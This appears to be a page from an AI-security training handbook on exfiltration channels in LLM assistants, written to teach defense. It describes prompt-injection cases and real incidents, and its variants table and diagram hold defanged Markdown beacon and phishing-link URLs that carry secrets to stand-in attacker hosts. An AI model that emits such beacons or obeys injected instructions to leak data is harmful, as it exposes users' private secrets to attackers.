<!-- asp:meta id=A05 level=201 status=reviewed last_reviewed=2026-11 template=attack -->
# Data exfiltration channels

> **ASP-A05** · 🟡 201 · Status: ✅ Reviewed · Last reviewed: 2026-11
>
> 🔁 **Classic analog:** XSS exfiltration; DNS tunnelling · 🏷️ **Framework IDs:** LLM02:2025, LLM05:2025, ASI01, ASI02, MCP01, MCP10

## TL;DR

Even if an AI assistant has zero outbound `curl` or `send_email` tools, attackers turn **Markdown image tags, allowlisted cloud proxies, expired CSP domains, link unfurlers, and writable shared threads** into **exfiltration channels** (Leg 3 of the Lethal Trifecta, `T04`). Stop exfiltration by removing unsafe client auto-fetches ([K21](../../07-defenses/techniques/K21-safe-rendering.md)), enforcing **strict egress allowlists ([K18](../../07-defenses/techniques/K18-egress-control.md))**, and **blocking untrusted sinks dynamically ([K13](../../07-defenses/techniques/K13-taint-tracking.md))**.

## 🔁 Classic analog

In classic web security (`F15`), once XSS runs inside a victim's page, attackers steal session secrets even behind strict API blocks by creating `<img>` beacons, abusing CSP-whitelisted third-party analytics domains, or encoding data into DNS lookups. AI chatbots and browsers re-create all of those egress channels inside rendered replies and server-side fetchers.

## How it works

### 1 · Trust-boundary data-flow diagram

```mermaid
flowchart LR
    classDef attacker fill:#24292f,stroke:#8b949e,color:#ffffff
    classDef secret fill:#fbefff,stroke:#8250df,color:#512a97
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00
    classDef external fill:#ddf4ff,stroke:#0969da,color:#0a3069

    Priv["🟪 Private Context / Secrets"]:::secret --> LLM["🧠 LLM"]:::untrusted
    Atk["⬛ Prompt Injection"]:::attacker --> LLM
    subgraph TB1 ["Trust boundary: chat UI / proxy / harness"]
        LLM -->|"channel 1: rendered UI"| Img["🟥 Markdown img / link / CSP proxy"]:::untrusted
        LLM -->|"channel 2: server fetch / tool"| Sink["🟦 Shared PR / Ticket / HTTP"]:::external
        Gate["🟨 Render Policy + Egress Proxy (K18 / K21)"]:::control
    end
    Img -->|"Missing Gate: browser leaks secret"| Atk
    Sink -->|"Missing Gate: tool posts secret"| Atk
    Gate -. "should govern rendering & egress" .- Img
    Gate -. "should govern outbound egress" .- Sink
    style TB1 fill:none,stroke:#cf222e,stroke-width:2px,stroke-dasharray:6 4
    linkStyle 1,4,5 stroke:#cf222e,stroke-width:3px
```

Removing HTTP tools from the model does not eliminate exfiltration if the user's browser auto-fetches Markdown images, passes links through allowlisted third-party proxies, or posts replies into attacker-visible threads.

### 2 · Attack sequence (zero-click Markdown / trusted-proxy beacon)

```mermaid
sequenceDiagram
    autonumber
    actor Atk as ⬛ Attacker
    participant AI as 🧠 LLM + Chat Harness
    participant UI as 🌐 Victim Browser / Client
    participant Relay as 🟦 Trusted Proxy / Expired CSP Host

    Note over AI: Context already holds private email/CRM records + injection
    AI-->>UI: Replies with ![beacon](https://allowed-proxy.invalid/x?d=BASE64_SECRET)
    UI->>UI: Renders Markdown image immediately (zero victim clicks)
    UI->>Relay: HTTP GET with secret encoded in URL query or path
    Relay-->>Atk: Attacker reads telemetry logs / purchased domain access logs
```

Because CSP and client proxies frequently permit large CDNs, SharePoint/Teams relays, GitHub Camo, or Azure Blob links, attackers disguise exfiltration URLs inside already-allowlisted destinations.

## Variants

| Variant | What changes | Example (defanged) |
|---|---|---|
| **Auto-fetched Markdown images** | Client browser immediately GETs remote `<img>` URLs | `![track](https://attacker.invalid/p?secret=TOKEN)` |
| **Trusted-proxy & CSP relay bypass** | Uses pre-signed image proxies, Google Apps Script, Azure Blob, or expired CSP domains | `https://github-camo.invalid/...` · `https://expired-csp.invalid/?s=DATA` |
| **Clickable phishing Markdown links** | Tricks victim into clicking an encoded re-auth link (`Slack AI`) | `[Click to reauthenticate](https://attacker.invalid/?api=KEY)` |
| **Server-side / Deep Research fetch** | Autonomous cloud browser/crawler visits attacker URL directly (`ShadowLeak`) | Background fetch tool requests `https://attacker.invalid/log?body=GMAIL` |
| **Shared data-store / thread writeback** | Writes secrets into public GitHub PR, Slack public channel, or support ticket reply | Agent answers support ticket with contents of `integration_tokens` table |

## Real incidents

- **🟨 ChatGPT Plugins & Writer.com Markdown exfil (2023):** Johann Rehberger (May 2023) and PromptArmor + Kai Greshake (Dec 2023) demonstrated indirect prompt injection forcing Markdown image renders to leak conversation secrets; Writer later disabled Markdown image & clickable link rendering.
- **🟧 Google Bard Apps Script CSP relay (Nov 2023):** Rehberger abused `script.google.com` allowed inside CSP to exfiltrate Google Workspace data (fixed by Google within ~1 month).
- **🟨 Slack AI clickable link exfil (PromptArmor, Aug 2024):** Public-channel prompt injection coerced Slack AI to copy a private-channel API key into a clickable Markdown link prompting the victim to "reauthenticate."
- **🟧 EchoLeak (`CVE-2025-32711`, Jun 2025):** Bypassed Microsoft 365 Copilot Markdown link restrictions via reference-style links and Teams/SharePoint CSP relays ([B01](../../06-breach-anatomies/B01-echoleak.md)).
- **🟨 AgentFlayer (Zenity, Aug 2025) & 🟧 ShadowLeak (Radware, Sep 2025):** AgentFlayer used Azure Blob image rendering from Drive connector data; ShadowLeak triggered cloud-side headless exfiltration from ChatGPT Deep Research Gmail tasks (`SecurityWeek`).
- **🟧 ForcedLeak (`B11`, Sep 2025) & 🟧 CamoLeak (Sep 2025):** ForcedLeak used a **$5 expired allowlisted domain** (`Noma Security`, CVSS 9.4 researcher); CamoLeak used GitHub pre-signed Camo URLs in Copilot Chat (`Legit Security`, CVSS 9.6 researcher).

## Defenses by layer

| Layer | Preventive | Detective | Responsive |
|---|---|---|---|
| **Model / prompt** | [K01 · Spotlighting](../../07-defenses/techniques/K01-spotlighting.md), [K06 · Dual LLM](../../07-defenses/techniques/K06-dual-llm.md) | Inspect generated text for anomalous external URL patterns | Strip generated external Markdown links |
| **Harness / tools** | [K13 · Taint tracking](../../07-defenses/techniques/K13-taint-tracking.md) + [D04 · Rule of Two](../../07-defenses/patterns/D04-breaking-the-trifecta.md); output schemas without arbitrary URLs | Monitor unusual query-parameter payloads on tool invocations | Drop outbound calls during tainted sessions |
| **Identity** | [K19 · Secret brokering](../../07-defenses/techniques/K19-secret-brokering.md) so raw tokens never enter context | Audit external-facing write permissions | Revoke compromised app/connector credentials |
| **Sandbox / egress** | [K21 · Safe rendering](../../07-defenses/techniques/K21-safe-rendering.md) (block remote images; strip link parameters); [K18 · Egress proxy](../../07-defenses/techniques/K18-egress-control.md) | Alert on high-entropy URL paths / DNS subdomain beacons | Purge stale domains from CSP allowlists immediately |
| **Human** | Display exact link target domains outside markdown anchor text ([D06](../../07-defenses/patterns/D06-human-in-the-loop.md)) | User phishing awareness on bot links | Report & rotate clicked/leaked data |
| **Monitoring** | Automated CSP expired-domain inventory checks | Correlate external DNS/HTTP egress with private-corpus reads | Trigger egress kill switch |

See the [techniques catalog](../../07-defenses/techniques/README.md) for details on each technique.

## Framework mapping

| Framework | ID |
|---|---|
| OWASP Top 10 for LLM Apps (2025) | `LLM02:2025` (Sensitive Information Disclosure), `LLM05:2025` (Improper Output Handling) |
| OWASP Top 10 for Agentic Applications (2026) | `ASI01` (Agent Goal Hijack), `ASI02` (Tool Misuse & Exploitation) |
| OWASP MCP Top 10 (2025) | `MCP01:2025` (Token Mismanagement), `MCP10:2025` (Context Injection & Over-Sharing) |
| MITRE ATLAS | `AML.T0077`, `AML.T0086`, `AML.T0025` |
| NIST AI 100-2 E2025 | Privacy / Abuse & Misuse |

## 🧪 Practice

- **Break-and-Fix lab:** [L03 · Markdown image exfiltration](../../labs/L03-markdown-image-exfil/README.md) — inject a Markdown image payload that exfiltrates a canary key via an HTTP render fetch, then implement URL rendering and egress controls in `app/policy.py`.

## ✅ Check yourself

<details><summary>Question 1: How did researchers exfiltrate private CRM leads in `ForcedLeak` (`B11`) despite strict Content Security Policy?</summary>

Salesforce Agentforce's CSP permitted an older allowlisted domain whose registration had expired. Researchers bought that expired domain for $5 and routed Markdown exfiltration requests straight through it.

</details>

<details><summary>Question 2: What separates `ShadowLeak` (Sep 2025) from classic Markdown-image exfiltration?</summary>

Classic Markdown image leaks require the **victim's client browser** to load an image URL. In `ShadowLeak`, OpenAI's server-side Deep Research agent made the outbound request from cloud infrastructure — bypassing client-side browser CSPs (`K18` egress control needed on the agent runtime itself).

</details>

<details><summary>Question 3: In Lab L03, why isn't stripping `![img](https://...)` regex strings while allowing `[Click](https://...)` or reference-style links sufficient?</summary>

Because reference-style Markdown (`[a]: https://...`, used in `EchoLeak` `B01`), clickable links (`Slack AI`), HTML `<img>` tags, and raw proxy fetches still carry URLs out; safe renderers allow only explicit safe schemes + verified internal asset hosts (`K21`).

</details>

## Sources

- [MSRC `CVE-2025-32711` (`EchoLeak`)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-32711) & [`arXiv:2509.10540`](https://arxiv.org/abs/2509.10540)
- [Noma Security (Sep 25, 2025), *ForcedLeak: Agent Risks Exposed in Salesforce Agentforce*](https://noma.security/blog/forcedleak-agent-risks-exposed-in-salesforce-agentforce/)
- [Legit Security (Sep 30, 2025), *CamoLeak: Critical GitHub Copilot Vulnerability Leaks Private Source Code*](https://www.legitsecurity.com/blog/camoleak-critical-github-copilot-vulnerability-leaks-private-source-code)
- [SecurityWeek (Sep 2025), *ChatGPT Deep Research Targeted in Server-Side Data Theft Attack (`ShadowLeak`)*](https://www.securityweek.com/chatgpt-deep-research-targeted-in-server-side-data-theft-attack/)
- [PromptArmor (Aug 20, 2024), *Slack AI Data Exfiltration*](https://promptarmor.substack.com/p/data-exfiltration-from-slack-ai-via) · [Zenity (Aug 6, 2025), *AgentFlayer*](https://labs.zenity.io/post/agentflayer-chatgpt-connectors-0click-attack-5b41)

---
<!-- BEGIN:NAV -->
[⬅ Prev: A04 · System-prompt leakage & secrets in prompts](../A04-system-prompt-leakage/README.md) · [📚 Part 4](../README.md) · [Next: A06 · Improper output handling ➡](../A06-improper-output-handling/README.md) · [🏠 Home](../../README.md)
<!-- END:NAV -->
